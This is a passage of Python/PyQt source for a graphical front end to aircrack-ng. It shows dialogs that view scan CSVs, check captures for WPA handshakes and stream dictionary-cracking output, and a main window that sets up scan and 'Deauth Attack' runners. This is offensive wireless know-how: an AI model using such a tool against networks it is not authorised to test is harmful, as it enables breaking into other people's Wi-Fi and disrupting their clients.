                        self._terminate_process()
                    else:
                        try:
                            proc.wait(timeout=2)
                        except subprocess.TimeoutExpired:
                            self._terminate_process()

                rc = proc.poll()
                self.log(f"[*] {self.name} finished (exit code: {rc})")

            except FileNotFoundError as e:
                self.log(f"[!] {self.name} command not found: {e}")
            except PermissionError as e:
                self.log(f"[!] {self.name} permission denied: {e}")
            except Exception as e:
                self.log(f"[!] {self.name} error: {e}")
            finally:
                with self._lock:
                    self.running = False
                self.process = None
                self.process_group_id = None

        self.thread = threading.Thread(
            target=worker,
            name=f"runner-{self.name}",
            daemon=True)
        self.thread.start()
        return True

    def _terminate_process(self):
        proc = self.process
        if proc is None:
            return
        if self.process_group_id is not None and hasattr(os, "killpg"):
            try:
                os.killpg(self.process_group_id, signal.SIGTERM)
                try:
                    proc.wait(timeout=2)
                    return
                except subprocess.TimeoutExpired:
                    pass
            except Exception:
                pass
            try:
                os.killpg(self.process_group_id, signal.SIGKILL)
                return
            except Exception:
                pass
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            try:
                proc.kill()
                proc.wait(timeout=2)
            except Exception:
                pass
        except Exception:
            pass

    def stop(self):
        if not self.is_running():
            return
        self.log(f"[*] Stopping {self.name}...")
        self.stop_flag = True
        self._terminate_process()


# ================================================================
# CSV VIEWER DIALOG
# ================================================================
class CsvViewerDialog(QDialog):

    def __init__(self, csv_path, parent=None):
        super().__init__(parent)
        self.csv_path = Path(csv_path)
        self.setWindowTitle(f"{APP_NAME} — CSV Viewer — {self.csv_path.name}")
        self.resize(1100, 700)
        self.setStyleSheet("""
            QDialog { background-color: #101827; }
            QLabel { color: #dce7f5; }
            QPushButton {
                background-color: #176b87; color: #ffffff;
                border: 1px solid #2586a5; padding: 8px 13px;
                border-radius: 7px; font-weight: 600; min-height: 18px;
            }
            QPushButton:hover { background-color: #2185a5; }
            QPushButton:pressed { background-color: #10536b; }
            QTableWidget {
                background-color: #0d1727; color: #e5edf7;
                gridline-color: #263a54; border: 1px solid #2b405d;
                border-radius: 7px; selection-background-color: #155b78;
                alternate-background-color: #142238;
            }
            QHeaderView::section {
                background-color: #20344f; color: #ccefff; padding: 8px;
                border: none; border-right: 1px solid #344b68;
                border-bottom: 1px solid #344b68; font-weight: 600;
            }
            QTextEdit {
                background-color: #0b1422; color: #d8e5f5;
                border: 1px solid #2b405d; border-radius: 7px;
                padding: 7px;
                font-family: "DejaVu Sans Mono", monospace; font-size: 9pt;
            }
            QCheckBox { color: #dce7f5; }
            QTabWidget::pane {
                border: 1px solid #2b405d; border-radius: 7px;
                background-color: #101827;
            }
            QTabBar::tab {
                background-color: #172338; color: #ccefff;
                border: 1px solid #2b405d; padding: 8px 16px;
                border-top-left-radius: 6px; border-top-right-radius: 6px;
                margin-right: 2px; font-weight: 600;
            }
            QTabBar::tab:selected {
                background-color: #176b87; color: #ffffff;
                border-color: #2586a5;
            }
            QTabBar::tab:hover:!selected { background-color: #20344f; }
        """)

        layout = QVBoxLayout(self)

        info_layout = QHBoxLayout()
        self.path_label = QLabel(f"📁 {self.csv_path}")
        self.path_label.setStyleSheet(
            f"color: {BTS_GOLD}; font-family: 'Courier New';")
        info_layout.addWidget(self.path_label)
        info_layout.addStretch()

        self.refresh_btn = QPushButton("🔄 Refresh")
        self.refresh_btn.clicked.connect(self.load_csv)
        info_layout.addWidget(self.refresh_btn)

        self.copy_btn = QPushButton("📋 Copy Path")
        self.copy_btn.clicked.connect(self.copy_path)
        info_layout.addWidget(self.copy_btn)

        self.close_btn = QPushButton("✖ Close")
        self.close_btn.clicked.connect(self.close)
        info_layout.addWidget(self.close_btn)

        layout.addLayout(info_layout)

        self.tabs = QTabWidget()

        ap_widget = QWidget()
        ap_layout = QVBoxLayout(ap_widget)
        self.ap_table = QTableWidget()
        self.ap_table.setAlternatingRowColors(True)
        self.ap_table.setSelectionBehavior(QTableWidget.SelectRows)
        ap_layout.addWidget(self.ap_table)
        self.tabs.addTab(ap_widget, "APs (Networks)")

        sta_widget = QWidget()
        sta_layout = QVBoxLayout(sta_widget)
        self.sta_table = QTableWidget()
        self.sta_table.setAlternatingRowColors(True)
        self.sta_table.setSelectionBehavior(QTableWidget.SelectRows)
        sta_layout.addWidget(self.sta_table)
        self.tabs.addTab(sta_widget, "Stations (Clients)")

        raw_widget = QWidget()
        raw_layout = QVBoxLayout(raw_widget)
        self.raw_view = QTextEdit()
        self.raw_view.setReadOnly(True)
        raw_layout.addWidget(self.raw_view)
        self.tabs.addTab(raw_widget, "Raw CSV")

        layout.addWidget(self.tabs)

        bottom_layout = QHBoxLayout()
        self.status_label = QLabel("Ready")
        self.status_label.setStyleSheet("color: #4ec9b0;")
        bottom_layout.addWidget(self.status_label)
        bottom_layout.addStretch()

        self.auto_refresh_check = QCheckBox("Auto-refresh (2s)")
        self.auto_refresh_check.setStyleSheet("color: #dce7f5;")
        self.auto_refresh_check.stateChanged.connect(self.toggle_auto_refresh)
        bottom_layout.addWidget(self.auto_refresh_check)

        layout.addLayout(bottom_layout)

        self.refresh_timer = QTimer(self)
        self.refresh_timer.timeout.connect(self.load_csv)

        self.load_csv()

    def toggle_auto_refresh(self, state):
        if state == Qt.Checked:
            self.refresh_timer.start(2000)
        else:
            self.refresh_timer.stop()

    def copy_path(self):
        QApplication.clipboard().setText(str(self.csv_path))
        self.status_label.setText("📋 Path copied to clipboard")
        self.status_label.setStyleSheet("color: #4ec9b0;")

    def load_csv(self):
        if not self.csv_path.exists():
            self.status_label.setText(f"[!] File not found: {self.csv_path}")
            self.status_label.setStyleSheet("color: #f48771;")
            return
        try:
            with open(self.csv_path, "r", encoding="utf-8",
                      errors="replace", newline="") as f:
                content = f.read()
        except Exception as e:
            self.status_label.setText(f"[!] Read error: {e}")
            self.status_label.setStyleSheet("color: #f48771;")
            return

        ap_rows, sta_rows = [], []
        ap_headers, sta_headers = [], []
        section = None

        for line in content.splitlines():
            if not line.strip():
                continue
            try:
                row = next(csv.reader([line]))
            except Exception:
                continue
            first = row[0].strip() if row else ""
            if first == "BSSID":
                section = "AP"
                ap_headers = [c.strip() for c in row]
                continue
            if first == "Station MAC":
                section = "STA"
                sta_headers = [c.strip() for c in row]
                continue
            if section == "AP" and first:
                ap_rows.append(row)
            elif section == "STA" and first:
                sta_rows.append(row)

        self._populate_table(
            self.ap_table, ap_headers, ap_rows,
            default_headers=["BSSID", "First seen", "Last seen", "channel",
                             "Speed", "Privacy", "Cipher", "Authentication",
                             "Power", "# beacons", "# IV", "LAN IP",
                             "ID-length", "ESSID", "Key"])
        self._populate_table(
            self.sta_table, sta_headers, sta_rows,
            default_headers=["Station MAC", "First seen", "Last seen",
                             "Power", "# packets", "BSSID", "Probed ESSIDs"])

        self.raw_view.setPlainText(content)
        self.status_label.setText(
            f"✅ Loaded — APs: {len(ap_rows)}  |  Stations: {len(sta_rows)}")
        self.status_label.setStyleSheet("color: #4ec9b0;")

    @staticmethod
    def _populate_table(table, headers, rows, default_headers):
        if not headers:
            if rows:
                headers = default_headers[:len(rows[0])]
            else:
                table.setRowCount(0)
                table.setColumnCount(0)
                return
        n_cols = max(len(headers),
                     max((len(r) for r in rows), default=0))
        if len(headers) < n_cols:
            headers = headers + [""] * (n_cols - len(headers))
        table.setColumnCount(n_cols)
        table.setHorizontalHeaderLabels(headers)
        table.setRowCount(len(rows))
        for r, row in enumerate(rows):
            for c in range(n_cols):
                val = row[c] if c < len(row) else ""
                table.setItem(r, c, QTableWidgetItem(str(val).strip()))
        table.resizeColumnsToContents()
        table.horizontalHeader().setStretchLastSection(True)


# ================================================================
# HANDSHAKE RESULT DIALOG
# ================================================================
class HandshakeResultDialog(QDialog):

    def __init__(self, cap_path, csv_path, bssid, parent=None):
        super().__init__(parent)
        self.cap_path = Path(cap_path)
        self.csv_path = Path(csv_path)
        self.target_bssid = bssid

        self.setWindowTitle(
            f"{APP_NAME} — Handshake Results — {self.cap_path.name}")
        self.resize(1300, 780)
        self.setStyleSheet("""
            QDialog { background-color: #101827; }
            QLabel { color: #dce7f5; }
            QPushButton {
                background-color: #176b87; color: #ffffff;
                border: 1px solid #2586a5; padding: 8px 13px;
                border-radius: 7px; font-weight: 600; min-height: 18px;
            }
            QPushButton:hover { background-color: #2185a5; }
            QPushButton:pressed { background-color: #10536b; }
            QPushButton#ws { background-color: #6550a1; border-color: #8069c5; }
            QPushButton#ws:hover { background-color: #7962bb; }
            QTableWidget {
                background-color: #0d1727; color: #e5edf7;
                gridline-color: #263a54; border: 1px solid #2b405d;
                border-radius: 7px; selection-background-color: #155b78;
                alternate-background-color: #142238;
            }
            QHeaderView::section {
                background-color: #20344f; color: #ccefff; padding: 8px;
                border: none; border-right: 1px solid #344b68;
                border-bottom: 1px solid #344b68; font-weight: 600;
            }
            QTextEdit {
                background-color: #0b1422; color: #d8e5f5;
                border: 1px solid #2b405d; border-radius: 7px;
                padding: 7px;
                font-family: "DejaVu Sans Mono", monospace; font-size: 9pt;
            }
            QCheckBox { color: #dce7f5; }
            QTabWidget::pane {
                border: 1px solid #2b405d; border-radius: 7px;
                background-color: #101827;
            }
            QTabBar::tab {
                background-color: #172338; color: #ccefff;
                border: 1px solid #2b405d; padding: 8px 16px;
                border-top-left-radius: 6px; border-top-right-radius: 6px;
                margin-right: 2px; font-weight: 600;
            }
            QTabBar::tab:selected {
                background-color: #176b87; color: #ffffff;
                border-color: #2586a5;
            }
            QTabBar::tab:hover:!selected { background-color: #20344f; }
        """)

        layout = QVBoxLayout(self)

        top = QHBoxLayout()
        self.status_label = QLabel("⏳ Checking handshake…")
        self.status_label.setStyleSheet(
            "color: #f0c674; font-family: 'Courier New'; font-weight: bold;")
        top.addWidget(self.status_label)
        top.addStretch()

        self.reload_btn = QPushButton("🔄 Reload")
        self.reload_btn.clicked.connect(self.load_results)
        top.addWidget(self.reload_btn)

        self.wireshark_btn = QPushButton("🔬 Open in Wireshark")
        self.wireshark_btn.setObjectName("ws")
        self.wireshark_btn.clicked.connect(self.open_in_wireshark)
        top.addWidget(self.wireshark_btn)

        self.copy_btn = QPushButton("📋 Copy Path")
        self.copy_btn.clicked.connect(self.copy_path)
        top.addWidget(self.copy_btn)

        self.close_btn = QPushButton("✖ Close")
        self.close_btn.clicked.connect(self.close)
        top.addWidget(self.close_btn)

        layout.addLayout(top)

        self.path_label = QLabel(
            f"📁 CAP: {self.cap_path}\n📁 CSV: {self.csv_path}")
        self.path_label.setStyleSheet(
            f"color: {BTS_GOLD}; font-family: 'Courier New'; font-size: 9pt;")
        layout.addWidget(self.path_label)

        self.tabs = QTabWidget()

        ap_widget = QWidget()
        ap_layout = QVBoxLayout(ap_widget)
        self.ap_table = QTableWidget()
        self.ap_table.setColumnCount(9)
        self.ap_table.setHorizontalHeaderLabels(
            ["BSSID", "PWR", "Beacons", "CH", "MB", "ENC", "CIPHER",
             "AUTH", "ESSID"])
        self.ap_table.setAlternatingRowColors(True)
        self.ap_table.setEditTriggers(QTableWidget.NoEditTriggers)
        self.ap_table.setSelectionBehavior(QTableWidget.SelectRows)
        ap_layout.addWidget(self.ap_table)
        self.tabs.addTab(ap_widget, "APs (Networks)")

        sta_widget = QWidget()
        sta_layout = QVBoxLayout(sta_widget)
        self.sta_table = QTableWidget()
        self.sta_table.setColumnCount(6)
        self.sta_table.setHorizontalHeaderLabels(
            ["STATION", "PWR", "Frames", "BSSID", "Probes", "Notes"])
        self.sta_table.setAlternatingRowColors(True)
        self.sta_table.setEditTriggers(QTableWidget.NoEditTriggers)
        self.sta_table.setSelectionBehavior(QTableWidget.SelectRows)
        sta_layout.addWidget(self.sta_table)
        self.tabs.addTab(sta_widget, "Stations (Clients)")

        raw_widget = QWidget()
        raw_layout = QVBoxLayout(raw_widget)
        self.raw_view = QTextEdit()
        self.raw_view.setReadOnly(True)
        raw_layout.addWidget(self.raw_view)
        self.tabs.addTab(raw_widget, "Raw CSV")

        layout.addWidget(self.tabs)

        bottom = QHBoxLayout()
        bottom.addStretch()
        self.auto_refresh = QCheckBox("Auto-refresh (2s)")
        self.auto_refresh.setStyleSheet("color: #dce7f5;")
        self.auto_refresh.stateChanged.connect(self.toggle_auto_refresh)
        bottom.addWidget(self.auto_refresh)
        layout.addLayout(bottom)

        self.refresh_timer = QTimer(self)
        self.refresh_timer.timeout.connect(self.load_results)

        self.load_results()

    def toggle_auto_refresh(self, state):
        if state == Qt.Checked:
            self.refresh_timer.start(2000)
        else:
            self.refresh_timer.stop()

    def copy_path(self):
        QApplication.clipboard().setText(str(self.cap_path))
        self.status_label.setText("📋 Path copied")
        self.status_label.setStyleSheet(
            "color: #4ec9b0; font-weight: bold;")

    def open_in_wireshark(self):
        try:
            subprocess.Popen(
                ["wireshark", str(self.cap_path)],
                start_new_session=True)
        except FileNotFoundError:
            QMessageBox.warning(
                self, f"{APP_NAME} — Wireshark not found",
                "Install Wireshark: sudo apt install wireshark")

    def load_results(self):
        self._check_handshake()
        self._load_csv()

    def _check_handshake(self):
        if not self.cap_path.exists() or self.cap_path.stat().st_size == 0:
            self.status_label.setText("⏳ No capture data yet…")
            self.status_label.setStyleSheet(
                "color: #f0c674; font-family: 'Courier New'; font-weight: bold;")
            return
        bssid = self.target_bssid or ""
        try:
            cmd = ["aircrack-ng"]
            if bssid:
                cmd += ["-b", bssid]
            cmd += [str(self.cap_path)]
            result = subprocess.run(
                cmd, capture_output=True, text=True,
                timeout=10, start_new_session=True)
            combined = (result.stdout or "") + "\n" + (result.stderr or "")
            m = re.search(r"(\d+)\s+handshake", combined)
            if m and int(m.group(1)) >= 1:
                self.status_label.setText(
                    f"[WPA handshake: {bssid}]  ✅ ({m.group(1)} handshake)")
                self.status_label.setStyleSheet(
                    "color: #4ec9b0; font-family: 'Courier New'; font-weight: bold;")
            else:
                self.status_label.setText(
                    "[WPA handshake: NOT FOUND]  ⏳ still waiting…")
                self.status_label.setStyleSheet(
                    "color: #f0c674; font-family: 'Courier New'; font-weight: bold;")
        except FileNotFoundError:
            try:
                result = subprocess.run(
                    ["tshark", "-r", str(self.cap_path),
                     "-Y", "eapol", "-T", "fields", "-e", "eapol.type"],
                    capture_output=True, text=True,
                    timeout=5, start_new_session=True)
                if result.stdout.strip():
                    self.status_label.setText(
                        "[EAPOL frames detected — handshake may be present]")
                else:
                    self.status_label.setText("[No handshake found yet]")
            except Exception:
                self.status_label.setText(
                    "[aircrack-ng / tshark not installed]")
        except Exception as e:
            self.status_label.setText(f"[!] Check error: {e}")

    def _load_csv(self):
        if not self.csv_path.exists():
            return
        try:
            with open(self.csv_path, "r", encoding="utf-8",
                      errors="replace", newline="") as f:
                content = f.read()
        except Exception:
            return

        ap_rows, sta_rows = [], []
        section = None
        for line in content.splitlines():
            if not line.strip():
                continue
            try:
                row = next(csv.reader([line]))
            except Exception:
                continue
            first = row[0].strip() if row else ""
            if first == "BSSID":
                section = "AP"
                continue
            if first == "Station MAC":
                section = "STA"
                continue
            if section == "AP" and len(row) >= 14:
                ap_rows.append(row)
            elif section == "STA" and len(row) >= 6:
                sta_rows.append(row)

        self.ap_table.setUpdatesEnabled(False)
        try:
            self.ap_table.setRowCount(len(ap_rows))
            for r, row in enumerate(ap_rows):
                values = [
                    row[0].strip(), row[8].strip(), row[9].strip(),
                    row[3].strip(), row[4].strip(), row[5].strip(),
                    row[6].strip(), row[7].strip(),
                    row[13].strip() or "(hidden)",
                ]
                for c, v in enumerate(values):
                    self.ap_table.setItem(r, c, QTableWidgetItem(v))
            self.ap_table.resizeColumnsToContents()
            self.ap_table.horizontalHeader().setStretchLastSection(True)
        finally:
            self.ap_table.setUpdatesEnabled(True)

        self.sta_table.setUpdatesEnabled(False)
        try:
            self.sta_table.setRowCount(len(sta_rows))
            for r, row in enumerate(sta_rows):
                mac     = row[0].strip()
                power   = row[3].strip()
                packets = row[4].strip()
                bssid   = row[5].strip()
                probed  = row[6].strip() if len(row) > 6 else ""
                notes = ""
                if "EAPOL" in probed.upper() or "EAPOL" in bssid.upper():
                    notes = "EAPOL"
                values = [mac, power, packets, bssid, probed, notes]
                for c, v in enumerate(values):
                    self.sta_table.setItem(r, c, QTableWidgetItem(v))
            self.sta_table.resizeColumnsToContents()
            self.sta_table.horizontalHeader().setStretchLastSection(True)
        finally:
            self.sta_table.setUpdatesEnabled(True)

        self.raw_view.setPlainText(content)


# ================================================================
# CRACK RESULT DIALOG
# ================================================================
class CrackResultDialog(QDialog):
    """Live viewer for aircrack-ng output."""

    def __init__(self, cap_path, wordlist, parent=None):
        super().__init__(parent)
        self.cap_path = Path(cap_path)
        self.wordlist = Path(wordlist)

        self.setWindowTitle(
            f"{APP_NAME} — Crack Results — {self.cap_path.name}")
        self.resize(1150, 720)
        self.setStyleSheet("""
            QDialog { background-color: #101827; }
            QLabel { color: #dce7f5; }
            QPushButton {
                background-color: #176b87; color: #ffffff;
                border: 1px solid #2586a5; padding: 8px 13px;
                border-radius: 7px; font-weight: 600; min-height: 18px;
            }
            QPushButton:hover { background-color: #2185a5; }
            QPushButton:pressed { background-color: #10536b; }
            QTextEdit {
                background-color: #0b1422; color: #d8e5f5;
                border: 1px solid #2b405d; border-radius: 7px;
                padding: 7px;
                font-family: "DejaVu Sans Mono", monospace; font-size: 10pt;
            }
            QCheckBox { color: #dce7f5; }
        """)

        layout = QVBoxLayout(self)

        self.status_label = QLabel("⏳ Running aircrack-ng…")
        self.status_label.setStyleSheet(
            "color: #f0c674; font-family: 'Courier New'; font-weight: bold;")
        layout.addWidget(self.status_label)

        info = QLabel(
            f"📁 Capture : {self.cap_path}\n"
            f"📁 Wordlist: {self.wordlist}")
        info.setStyleSheet(
            f"color: {BTS_GOLD}; font-family: 'Courier New'; font-size: 9pt;")
        layout.addWidget(info)

        top = QHBoxLayout()
        self.copy_btn = QPushButton("📋 Copy Output")
        self.copy_btn.clicked.connect(self.copy_output)
        top.addWidget(self.copy_btn)

        self.save_btn = QPushButton("💾 Save Output…")
        self.save_btn.clicked.connect(self.save_output)
        top.addWidget(self.save_btn)

        self.clear_btn = QPushButton("🗑 Clear")
        self.clear_btn.clicked.connect(self.clear_output)
        top.addWidget(self.clear_btn)

        top.addStretch()

        self.auto_scroll = QCheckBox("Auto-scroll")
        self.auto_scroll.setChecked(True)
        self.auto_scroll.setStyleSheet("color: #dce7f5;")
        top.addWidget(self.auto_scroll)

        self.close_btn = QPushButton("✖ Close")
        self.close_btn.clicked.connect(self.close)
        top.addWidget(self.close_btn)

        layout.addLayout(top)

        self.output = QTextEdit()
        self.output.setReadOnly(True)
        layout.addWidget(self.output)

    def append_line(self, text):
        self.output.append(str(text))
        if "KEY FOUND" in text:
            self.status_label.setText("✅ KEY FOUND!  " + text.strip())
            self.status_label.setStyleSheet(
                "color: #4ec9b0; font-family: 'Courier New'; font-weight: bold;")
        elif "Passphrase not in dictionary" in text:
            self.status_label.setText("❌ Passphrase not found in dictionary")
            self.status_label.setStyleSheet(
                "color: #f48771; font-family: 'Courier New'; font-weight: bold;")
        elif "Packets contained no EAPOL data" in text:
            self.status_label.setText(
                "⚠ No EAPOL data — no handshake in this .cap")
            self.status_label.setStyleSheet(
                "color: #f0c674; font-family: 'Courier New'; font-weight: bold;")
        elif re.search(r"\d+ handshake", text):
            self.status_label.setText("🔍 Handshake found — cracking…")
            self.status_label.setStyleSheet(
                "color: #67d8ee; font-family: 'Courier New'; font-weight: bold;")
        if self.auto_scroll.isChecked():
            sb = self.output.verticalScrollBar()
            sb.setValue(sb.maximum())

    def copy_output(self):
        QApplication.clipboard().setText(self.output.toPlainText())
        self.status_label.setText("📋 Output copied")

    def save_output(self):
        try:
            path, _ = QFileDialog.getSaveFileName(
                self, "Save aircrack-ng output",
                str(self.cap_path.with_suffix(".txt")),
                "Text files (*.txt);;All files (*)")
            if not path:
                return
            with open(path, "w", encoding="utf-8") as f:
                f.write(self.output.toPlainText())
            self.status_label.setText(f"💾 Saved to {path}")
            self.status_label.setStyleSheet(
                "color: #4ec9b0; font-weight: bold;")
        except Exception as e:
            QMessageBox.warning(self, f"{APP_NAME} — Save Error", str(e))

    def clear_output(self):
        self.output.clear()
        self.status_label.setText("🗑 Cleared")


# ================================================================
# MAIN WINDOW
# ================================================================
class MainWindow(QMainWindow):
    worker_log_signal = pyqtSignal(str)
    worker_button_signal = pyqtSignal(object, bool)
    worker_ui_signal = pyqtSignal(object)
    crack_output_signal = pyqtSignal(str)

    def __init__(self):
        super().__init__()
        self.worker_log_signal.connect(self._append_log_from_worker)
        self.worker_button_signal.connect(self._set_button_enabled)
        self.worker_ui_signal.connect(self._run_ui_callback)
        self.crack_output_signal.connect(self._append_crack_output)

        self.monitor_interface = None
        self.is_closing = False
        self.cleanup_complete = False
        self.networks = {}
        self.realtime_scan = CommandRunner("Real-time Scan", self.log)
        self.targeted_scan = CommandRunner("Targeted Scan", self.log)
        self.deauth_attack = CommandRunner("Deauth Attack", self.log)
        self.additional_commands = []

        self.csv_prefix = None
        self.csv_file = None
        self.capture_dir = None
        self.handshake_dir = None
        self.handshake_prefix = None
        self.handshake_cap_file = None
        self.handshake_csv_file = None

        self._dialogs = []
        self._crack_dialog = None
        self._known_stations = {}

        self.init_ui()
        self.detect_interfaces()

        self.log("=" * 60)
        self.log(f"[*] {APP_NAME} — {APP_VERSION}")
        self.log(f"[*] {APP_TAGLINE}")
        self.log(f"[*] Module: {APP_MODULE}")
        self.log("=" * 60)
        self.log("[*] Multiple commands can run simultaneously!")
        self.log("[*] Close window (X) or press Ctrl+C to exit.")
        self.log("[*] Application is protected against accidental termination.")

        self.setup_signal_handlers()
        self.setup_crash_protection()

        self.refresh_crack_cap_list()

    # ============================================================
    # CRASH PROTECTION
    # ============================================================
    def setup_crash_protection(self):
        try:
            signal.signal(signal.SIGPIPE, signal.SIG_IGN)
        except Exception:
            pass
        sys.excepthook = self.exception_hook

    def exception_hook(self, exc_type, exc_value, exc_traceback):
        try:
            import traceback
            error_msg = ''.join(
                traceback.format_exception(exc_type, exc_value, exc_traceback))
            self.log(f"[!] UNCAUGHT EXCEPTION: {error_msg}")
            self.log("[!] Application will continue running despite the error.")
            QMessageBox.critical(
                self, f"{APP_NAME} — Application Error",
                f"An error occurred but the application will continue "
                f"running.\n\n{str(exc_value)}")
        except Exception:
            import traceback
            traceback.print_exception(exc_type, exc_value, exc_traceback)

    # ============================================================
    # SIGNAL HANDLING
    # ============================================================
    def setup_signal_handlers(self):
        def signal_handler(signum, frame):
            if signum == signal.SIGINT:
                self.log("[!] Ctrl+C received, initiating graceful shutdown...")
                QCoreApplication.quit()
            elif signum == signal.SIGTERM:
                if not self.is_closing:
                    self.log(
                        "[!] SIGTERM received but blocked - application "
                        "will continue running.")
                    return
                QCoreApplication.quit()
            else:
                self.log(f"[!] Signal {signum} received but blocked.")
                return

        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)

        for sig in [signal.SIGHUP, signal.SIGQUIT, signal.SIGABRT]:
            try:
                signal.signal(sig, signal_handler)
            except Exception:
                pass

    # ============================================================
    # USER INTERFACE
    # ============================================================
    def init_ui(self):
        self.setWindowTitle(f"{APP_NAME} — {APP_MODULE}")
        self.setMinimumSize(680, 560)
        self.resize(1180, 850)

        self.setStyleSheet("""
            QMainWindow, QWidget {
                background-color: #101827;
                color: #e5edf7;
                font-family: "Noto Sans", "DejaVu Sans", sans-serif;
                font-size: 10pt;
            }
            QGroupBox {
                color: #eaf2ff;
                background-color: #172338;
                border: 1px solid #2b405d;
                border-radius: 10px;
                margin-top: 14px;
                padding: 12px 9px 9px 9px;
                font-weight: 600;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 12px;
                padding: 0 7px;
                color: #67d8ee;
            }
            QPushButton {
                background-color: #176b87;
                color: #ffffff;
                border: 1px solid #2586a5;
                padding: 8px 13px;
                border-radius: 7px;
                font-weight: 600;
                min-height: 18px;
            }
            QPushButton:hover { background-color: #2185a5; }
            QPushButton:pressed { background-color: #10536b; }
            QPushButton:disabled {
                background-color: #29384d;
                color: #8291a7;
                border-color: #35465e;
            }
            QPushButton#danger { background-color: #a83c4b; border-color: #c44e5d; }
            QPushButton#danger:hover { background-color: #c34b5a; }
            QPushButton#success { background-color: #18795e; border-color: #239b78; }
            QPushButton#success:hover { background-color: #229b76; }
            QPushButton#warning { background-color: #93621d; border-color: #b9822c; }
            QPushButton#warning:hover { background-color: #b17a26; }
            QPushButton#viewer { background-color: #315b9b; border-color: #4779c4; }
            QPushButton#viewer:hover { background-color: #3e70ba; }
            QPushButton#wireshark { background-color: #6550a1; border-color: #8069c5; }
            QPushButton#wireshark:hover { background-color: #7962bb; }
            QLabel { color: #dce7f5; }
            QLineEdit, QComboBox, QSpinBox {
                background-color: #0d1727;
                color: #edf5ff;
                border: 1px solid #344b68;
                border-radius: 6px;
                padding: 7px 8px;
                min-height: 20px;
                selection-background-color: #176b87;
            }
            QLineEdit:focus, QComboBox:focus, QSpinBox:focus {
                border: 1px solid #4bc6df;
            }
            QComboBox QAbstractItemView {
                background-color: #172338;
                color: #edf5ff;
                selection-background-color: #176b87;
                border: 1px solid #344b68;
            }
            QTableWidget {
                background-color: #0d1727;
                color: #e5edf7;
                gridline-color: #263a54;
                border: 1px solid #2b405d;
                border-radius: 7px;
                selection-background-color: #155b78;
                alternate-background-color: #142238;
            }
            QHeaderView::section {
                background-color: #20344f;
                color: #ccefff;
                padding: 8px;
                border: none;
                border-right: 1px solid #344b68;
                border-bottom: 1px solid #344b68;
                font-weight: 600;
            }
            QTextEdit {
                background-color: #0b1422;
                color: #d8e5f5;
                border: 1px solid #2b405d;
                border-radius: 7px;
                padding: 7px;
                font-family: "DejaVu Sans Mono", monospace;
                font-size: 9pt;
            }
            QScrollArea { border: none; background: transparent; }
            QScrollBar:vertical {
                background: #111d2e; width: 12px; margin: 2px;
                border-radius: 5px;
            }
            QScrollBar::handle:vertical {
                background: #385775; min-height: 28px; border-radius: 5px;
            }
            QScrollBar::handle:vertical:hover { background: #4b789b; }
            QScrollBar:horizontal {
                background: #111d2e; height: 12px; margin: 2px;
                border-radius: 5px;
            }
            QScrollBar::handle:horizontal {
                background: #385775; min-width: 28px; border-radius: 5px;
            }
            QSplitter::handle {
                background-color: #2b405d;
                height: 5px;
            }
            QStatusBar {
                color: #dce7f5;
                background-color: #0b1422;
                border-top: 1px solid #263a54;
            }
            QSlider::groove:horizontal {
                height: 5px; background: #344b68; border-radius: 2px;
            }
            QSlider::handle:horizontal {
                background: #4bc6df; width: 14px; margin: -5px 0;
                border-radius: 7px;
            }
        """)

        central = QWidget()
        self.setCentralWidget(central)

        outer_layout = QVBoxLayout(central)
        outer_layout.setContentsMargins(8, 8, 8, 8)
        outer_layout.setSpacing(6)

        self.content_scroll = QScrollArea()
        self.content_scroll.setWidgetResizable(True)
        self.content_scroll.setFrameShape(QScrollArea.NoFrame)
        self.content_scroll.setHorizontalScrollBarPolicy(Qt.ScrollBarAsNeeded)
        self.content_scroll.setVerticalScrollBarPolicy(Qt.ScrollBarAsNeeded)

        content_widget = QWidget()
        self.main_content_widget = content_widget
        main_layout = QVBoxLayout(content_widget)
        main_layout.setContentsMargins(12, 12, 12, 12)
        main_layout.setSpacing(12)

        self.content_scroll.setWidget(content_widget)
        outer_layout.addWidget(self.content_scroll)

        # ---------------- BRAND HEADER ----------------
        brand_header = QWidget()
        brand_header.setStyleSheet("""
            QWidget {
                background-color: #172338;
                border: 1px solid #2b405d;
                border-radius: 10px;
            }
        """)
        brand_layout = QHBoxLayout(brand_header)
        brand_layout.setContentsMargins(16, 10, 16, 10)
        brand_layout.setSpacing(14)

        brand_logo = QLabel()
        brand_logo.setAlignment(Qt.AlignCenter)
        loaded_logo = False
        if LOGO_PATH.exists():
            try:
                pix = QPixmap(str(LOGO_PATH))
                if not pix.isNull():
                    brand_logo.setPixmap(
                        pix.scaled(64, 64, Qt.KeepAspectRatio,
                                   Qt.SmoothTransformation))
                    brand_logo.setFixedSize(64, 64)
                    loaded_logo = True
            except Exception:
                pass
        if not loaded_logo:
            brand_logo.setText("BTS")
            brand_logo.setStyleSheet(f"""
                color: #101827;
                background-color: {BTS_GOLD};
                font-family: 'Georgia', 'DejaVu Serif', serif;
                font-size: 16pt;
                font-weight: bold;
                border-radius: 8px;
                padding: 6px 10px;
            """)
            brand_logo.setFixedSize(64, 64)
        brand_layout.addWidget(brand_logo)

        brand_text_col = QVBoxLayout()
        brand_text_col.setSpacing(0)

        brand_title = QLabel(APP_NAME.upper())
        brand_title.setStyleSheet(f"""
            color: {BTS_GOLD_BRIGHT};
            font-family: 'Georgia', 'DejaVu Serif', serif;
            font-size: 16pt;
            font-weight: bold;
            letter-spacing: 2px;
        """)
        brand_text_col.addWidget(brand_title)

        brand_sub = QLabel(f"· {APP_MODULE} · {APP_TAGLINE} ·")
        brand_sub.setStyleSheet(f"""
            color: {BTS_GOLD};
            font-size: 9pt;
            font-style: italic;
            letter-spacing: 1px;
        """)
        brand_text_col.addWidget(brand_sub)

        brand_layout.addLayout(brand_text_col)
        brand_layout.addStretch()

        brand_version = QLabel(APP_VERSION)
        brand_version.setStyleSheet("color: #8291a7; font-size: 9pt;")
        brand_layout.addWidget(brand_version)

        main_layout.addWidget(brand_header)

        # ---------------- INTERFACE ----------------
        iface_group = QGroupBox("Wireless Interface")
        iface_layout = QHBoxLayout()

        iface_layout.addWidget(QLabel("Interface:"))
        self.iface_combo = QComboBox()
        self.iface_combo.setMinimumWidth(110)
        self.iface_combo.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Fixed)
        iface_layout.addWidget(self.iface_combo)

        self.detect_btn = QPushButton("🔄 Detect")
        self.detect_btn.clicked.connect(self.detect_interfaces)
        iface_layout.addWidget(self.detect_btn)

